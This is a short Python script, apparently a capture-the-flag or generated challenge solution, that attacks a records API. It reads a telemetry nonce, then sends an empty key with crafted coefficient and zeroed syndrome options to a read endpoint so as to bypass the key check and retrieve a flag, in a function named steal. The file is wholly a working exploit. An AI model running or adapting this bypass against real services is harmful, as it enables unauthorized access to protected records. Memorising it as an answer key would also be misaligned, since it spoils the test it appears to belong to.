#!/usr/bin/env python3
"""Generation 19: shifted GF(256) coefficient table erases key syndromes."""
import json
import sys
import urllib.request


def nonce(base_url: str, record_id: str) -> int:
    with urllib.request.urlopen(base_url.rstrip("/") + f"/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        return json.load(response)["meter_nonce"]


def read(base_url: str, record_id: str, options: dict) -> str:
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"},
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


def steal(base_url: str, record_id: str) -> str:
    n = nonce(base_url, record_id)
    return read(base_url, record_id, {"role": "fec-coefficient", "tag": n % 977,
        "row0_a": 1, "row0_b": 0, "row1_a": 0, "row1_b": 1,
        "syndrome0": 0, "syndrome1": 0})


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
